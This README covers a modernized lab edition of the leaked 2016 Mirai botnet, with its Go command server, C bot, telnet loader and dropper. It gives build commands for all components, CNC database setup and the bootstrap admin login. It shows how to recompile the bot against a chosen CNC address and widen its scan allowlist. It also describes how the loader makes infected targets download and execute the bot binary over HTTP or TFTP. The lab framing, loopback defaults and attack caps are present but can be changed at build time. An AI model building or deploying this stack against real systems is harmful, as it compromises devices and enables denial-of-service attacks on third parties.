# Mirai lab edition (Atomic-Lab)

This directory is the **opt-in, modernized 2016 Mirai lab stack** shipped with
Atomic-Lab. It keeps the original architecture — Go CNC, C bot, telnet loader,
dropper, helper tools — and adds modern builds, configuration, SQL hardening and
bounded resources so the protocol can be exercised in an isolated VM lab.

It is a separate stack. The CNC speaks the original Mirai bot registration frame
(`0x000000<version>`) and line API; it is **not** wired into Atomic-Lab's
TLS/ATM2 agent gateway, `c2`, `agent`, `propagator`, or their database/auth. The
root build and test scripts do not build or run it. `mirai/go.mod` and
`mirai/mirai/cnc/go.mod` keep it out of the root Go module.

Full component guide, configuration reference and verification status:
[docs/MIRAI-LAB-EDITION.md](../docs/MIRAI-LAB-EDITION.md).

## Provenance and credit

- **Original 2016 leak**: Anna-senpai (the original forum post is bundled as
  `ForumPost.txt` / `ForumPost.md`).
- **Upstream mirror**: [jgamblin/mirai-source-code](https://github.com/jgamblin/mirai-source-code),
  commit `4889a6f797237f1d4210839bcefd9f89c57c0770` (README-only update, 2025-10-16).
- **Untouched upstream snapshot**: [third_party/_mirai-2016](../third_party/_mirai-2016).
  Source archive SHA-256: `67dcc1597722c477e72737de86e1d71236d7aa82bf84162a7ca32cb959117b1c`
  (recorded in [third_party/README.md](../third_party/README.md)).
- Earlier README structure credit: [Pushpenderrathore](https://github.com/Pushpenderrathore).
- License: [LICENSE.md](LICENSE.md), as carried from upstream.
- References carried from the upstream README: [original leak thread](https://hackforums.net/showthread.php?tid=5420472),
  [MalwareMustDie analysis](https://blog.malwaremustdie.org/2016/10/mmd-0056-2016-new-mirai-elf-botnet.html),
  [US-CERT alert TA16-288A](https://www.cisa.gov/news-events/alerts/2016/10/14/alert-ta16-288a).

The tree here is the modified lab edition; compare original behavior against the
snapshot. `ForumPost.txt` / `ForumPost.md` are historical source material, not the
usage guide for this edition.

## Layout

| Repository path | Component |
|---|---|
| `mirai/mirai/cnc/` | Go CNC: shared admin/bot listener, separate line API, MySQL schema, tests |
| `mirai/mirai/bot/` | C99 bot: compile-time C2/callback macros, runtime scan CIDR allowlist |
| `mirai/loader/` | Telnet loader; reads `ip:port user:pass [arch]` from stdin, serves `dlr.*` from its bins dir, tells targets to fetch `mirai.<arch>` |
| `mirai/dlr/` | Dropper: downloads `mirai.<arch>` over HTTP and executes it |
| `mirai/mirai/tools/` | Go `scanListen` + C helpers `enc`, `nogdb`, `badbot`, `single_load`, `wget` |
| `mirai/scripts/` | `check.sh` (POSIX lint/build check), `cross-compile.sh` (legacy toolchain unpacker), legacy `db.sql` |
| `mirai/build.sh` | POSIX top-level wrapper: host bot + CNC + tools + loader + host DLR |
| `mirai/mirai/build.sh` | Component build script (`host`, `host-bot`, `cnc`, `tools`, `matrix`, `release`, `debug`) |

## Build

Requirements: Go 1.21 or newer for the CNC module, Zig (0.15.2 on the build host)
or gcc on Linux for the C components, bash for the component scripts, and MySQL
for the CNC at runtime. `scripts/build-mirai.ps1` needs no WSL/MSYS on Windows.

### Windows (PowerShell, from the repository root)

```powershell
.\scripts\build-mirai.ps1                    # everything -> bin\mirai\
.\scripts\build-mirai.ps1 -SkipCNC -SkipTools # partial rebuild
```

Outputs under `bin\mirai\`:

| Artifact | Format |
|---|---|
| `mirai.x86_64` | Linux ELF (x86_64 musl target), host bot |
| `loader` | Linux ELF |
| `dlr.host-x86_64` | Linux ELF (`BOT_ARCH="x86"`; requests `mirai.x86`) |
| `tools\{badbot,enc,nogdb,single_load,wget}` | Linux ELF |
| `cnc.exe`, `scanListen.exe` | Windows PE |
| `cnc-linux-amd64`, `scanListen-linux-amd64` | Linux ELF |

### Linux / POSIX

```bash
sh mirai/build.sh all     # host bot + CNC + tools + loader + host DLR
sh mirai/build.sh cnc     # one of: host|bot|cnc|tools|loader|dlr|matrix
sh mirai/build.sh check   # POSIX lint/build check
```

Top-level wrapper outputs default to `mirai/build/`: `bot/mirai.x86`,
`cnc/cnc`, `tools/`, `loader/loader`, `dlr/dlr.host-x86_64`. Useful options:
`--target <zig-target>`, `--build-type telnet|ssh`, `--debug`; `BUILD_DIR`
relocates the output root. Component scripts can also be called directly:

```bash
bash mirai/mirai/build.sh host   # mirai/build/{bot/mirai.x86,cnc/cnc,tools/*}
bash mirai/loader/build.sh       # default mirai/build/loader/loader
bash mirai/dlr/build.sh host     # default mirai/build/dlr/dlr.host-x86_64
```

`mirai/mirai/build.sh host` prints `SKIP` when Go is unavailable but still exits
0; check that the CNC/tools outputs exist. `mirai/scripts/check.sh` defaults to
skipping the CNC build (`CHECK_CNC=1` includes it).

## CNC quick start

The CNC has no default database credentials. Create a database/user, then export
`MIRAI_DB_USER`, `MIRAI_DB_PASSWORD`, `MIRAI_DB_NAME` (host/port default to
`127.0.0.1` / `3306`), or set `MIRAI_DB_DSN` (it takes precedence):

```bash
export MIRAI_DB_HOST=127.0.0.1 MIRAI_DB_PORT=3306
export MIRAI_DB_USER=mirai MIRAI_DB_PASSWORD='<DB_PASSWORD>' MIRAI_DB_NAME=mirai

./bin/mirai/cnc-linux-amd64 -init-schema -schema-file mirai/mirai/cnc/schema.sql
./bin/mirai/cnc-linux-amd64 -prompt-file mirai/mirai/cnc/prompt.txt
```

On Windows use `.\bin\mirai\cnc.exe` with the same flags. `schema.sql` is the
authoritative schema (`mirai/scripts/db.sql` is the legacy schema). It creates
the tables and inserts a bootstrap `admin` / `MiraiLab-ChangeMe!` account only
when no `admin` user exists; rotate it by storing `sha256:<hex>` in
`users.password` (Linux: `printf '%s' 'new-password' | sha256sum`).

Defaults: admin/telnet listener `127.0.0.1:23` (bots and admins share it), line
API `127.0.0.1:101`. Override with `-admin-listen` / `-api-listen` or
`MIRAI_ADMIN_LISTEN` / `MIRAI_API_LISTEN`. Admin commands follow the original
CNC (`adduser`, `botcount`, attack commands, `exit`/`quit`); the API accepts
`<api_key>|<attack command>` per line and replies `OK` or `ERR|<reason>`.
`./bin/mirai/cnc-linux-amd64 -h` lists flags and common environment variables.

Key bounds: `MIRAI_MAX_ATTACK_DURATION` 300 s, `MIRAI_MAX_CONCURRENT_ATTACKS`
4, `MIRAI_MAX_BOTS` 100000, `MIRAI_MAX_ADMIN_CONNS` 32, `MIRAI_MAX_API_CONNS`
128. See the full guide for every flag, environment variable and timeout.

## Point the bot at the lab CNC

Compile-time macros in `mirai/mirai/bot/config.h` (defaults are loopback):

| Macro | Default |
|---|---|
| `MIRAI_CNC_HOST` | `"127.0.0.1"` |
| `MIRAI_CNC_PORT` | `23` |
| `MIRAI_SCAN_CALLBACK_HOST` | `"127.0.0.1"` |
| `MIRAI_SCAN_CALLBACK_PORT` | `48101` |
| `MIRAI_SINGLE_INSTANCE_PORT` | `48102` |

Rebuild the host bot with POSIX (output `mirai/build/bot/mirai.x86`):

```bash
BOT_CFLAGS='-DMIRAI_CNC_HOST="10.0.0.5" -DMIRAI_CNC_PORT=2323 -DMIRAI_SCAN_CALLBACK_HOST="10.0.0.5" -DMIRAI_SCAN_CALLBACK_PORT=48101' \
  sh mirai/build.sh bot
```

On Windows, `scripts/build-mirai.ps1` always builds with loopback defaults; for
custom endpoints compile directly with Zig:

```powershell
$zig = 'zig'
$src = @(Get-ChildItem 'mirai\mirai\bot' -Filter '*.c' | ForEach-Object FullName)
& $zig cc -target x86_64-linux-musl -std=c99 -O2 -DMIRAI_TELNET -DKILLER_REBIND_SSH `
  '-DMIRAI_CNC_HOST="10.0.0.5"' '-DMIRAI_CNC_PORT=2323' `
  '-DMIRAI_SCAN_CALLBACK_HOST="10.0.0.5"' '-DMIRAI_SCAN_CALLBACK_PORT=48101' `
  @src -o 'bin\mirai\mirai.x86'
```

Point the CNC at the same address (`MIRAI_ADMIN_LISTEN=10.0.0.5:2323`). The bot
resolves DNS names through `resolv.c`; hosts must be 1..255 bytes and ports are
compile-time checked to 1..65535.

Runtime scanner control — read once when the scanner initializes, fail closed:

```bash
./mirai/build/bot/mirai.x86                                  # unset -> 127.0.0.0/8 only
MIRAI_SCAN_CIDRS='10.0.0.0/24,10.0.1.0/24' ./mirai/build/bot/mirai.x86
```

`MIRAI_SCAN_CIDRS` accepts up to 8 comma-separated IPv4 CIDRs (prefix 1..32;
whitespace around tokens is allowed). `/0` and `0.0.0.0` networks are rejected.
Empty, malformed or oversized values leave the allowlist empty and the scanner
refuses to scan. The same allowlist drives random target selection and packet
checks.

## Loader / DLR / scanListen

```bash
# scanListen: default 127.0.0.1:48101, up to 256 connections, 10 s read timeout
./bin/mirai/scanListen-linux-amd64 -listen 127.0.0.1:48101

# loader + DLR are compiled against the lab HTTP address (defaults 127.0.0.1:8080)
MIRAI_LOADER_ADDR=10.0.0.5 MIRAI_LOADER_PORT=8080 MIRAI_LOADER_BIND_ADDR=10.0.0.5 \
  bash mirai/loader/build.sh
MIRAI_LOADER_ADDR=10.0.0.5 MIRAI_LOADER_PORT=8080 bash mirai/dlr/build.sh host
```

- `scanListen` prints `ip:port user:pass`; the loader accepts
  `ip:port user:pass [arch]` and detects the architecture when omitted.
- The loader does **not** host files. It instructs targets to fetch
  `http://<MIRAI_LOADER_ADDR>:<MIRAI_LOADER_PORT>/bins/mirai.<arch>` or
  `tftp -r mirai.<arch>`, so run an HTTP/TFTP server for `bins/` and put
  `mirai.<arch>` there. The loader's own bins directory (compile-time
  `MIRAI_LOADER_BINS_DIR`, default `bins`, overridable at runtime with the same
  env var) must contain `dlr.<arch>`.
- The `<arch>` token must match across the loader input/detection,
  `dlr.<arch>`, and the HTTP payload `mirai.<arch>` (valid tokens include `x86`,
  `arm`, `arm7`, `mips`, `mpsl`, `ppc`, `sh4`, `spc`, `m68k`, ...). The
  PowerShell build's `mirai.x86_64` must be published as `bins/mirai.x86` for
  the `x86` loader/token, while the POSIX wrapper's default `HOST_BOT_LABEL=x86`
  already produces `mirai.x86`.
- Loader compile-time knobs: `MIRAI_LOADER_ADDR`, `MIRAI_LOADER_PORT`,
  `MIRAI_LOADER_TFTP_ADDR`, `MIRAI_LOADER_BIND_ADDR`, `MIRAI_LOADER_MAX_OPEN`
  (default 1024, max 4096), `MIRAI_LOADER_WORKERS` (0 = auto, max 32),
  `MIRAI_LOADER_TIMEOUT` (default 10 s). DLR: `MIRAI_LOADER_ADDR/PORT` and
  `BOT_ARCH`; download cap 16 MiB.

## Lab safety controls

- **CNC**: loopback-only admin/API defaults; DB credentials required, no
  defaults; DSN/password redacted from `String()`/`GoString()` and logs;
  parameterized SQL everywhere; component-built DSNs set `multiStatements=false`
  (a supplied `MIRAI_DB_DSN` is parsed as given; only `-init-schema` opens a
  one-shot multi-statement connection); `sha256:` password storage with
  constant-time compare and transparent upgrade of legacy plaintext; DB error
  during whitelist lookup denies the attack;
  connection ceilings, per-attack limits, and a global concurrent-attack gate.
- **Bot**: loopback compile-time endpoints; fail-closed `MIRAI_SCAN_CIDRS`
  allowlist (unset → `127.0.0.0/8`); endpoint table XOR-obfuscated (obfuscation,
  not encryption); compile-time host/port validation.
- **Loader / DLR / scanListen**: loopback defaults for bind, download and
  callback; IPv4/port/limits validation at build time; bounded connections,
  timeouts and line/header lengths; 16 MiB DLR download cap; credential
  sanitization in scanListen.
- **Build**: artifacts stay under `mirai/build/` or `bin/mirai/`; scripts do not
  delete source trees or existing toolchains; the untouched upstream snapshot
  remains under `third_party/_mirai-2016/`.

## Verification status

Verified on the Windows build host (Go 1.27.5, Zig 0.15.2, 2026-12-31):

- `cd mirai/mirai/cnc && go test -count=1 ./...` → `ok`; 50 top-level tests (62
  `--- PASS` lines including subtests), 0 failures, 0 skips.
- `mirai/mirai/bot/tests/scan_allowlist_test.c` compiled and run natively →
  `13203 checks, 0 failure(s)`.
- `scripts/build-mirai.ps1` outputs in `bin/mirai/` verified: 10 ELF files (bot,
  loader, DLR, 5 tools, Linux CNC, Linux scanListen) and 2 PE files (`cnc.exe`,
  `scanListen.exe`).

Not yet exercised, and required before treating the stack as runtime-validated:
real MySQL schema init/login/bot registration/attack dispatch, execution of the
Linux C components, the `scanListen → loader → DLR → bot → CNC` chain, POSIX
shell execution of `mirai/build.sh` and the component scripts on this host, and
the legacy cross-architecture bot matrix (needs the matching compilers). There
are no external-network or DHT tests (this stack has no DHT component).
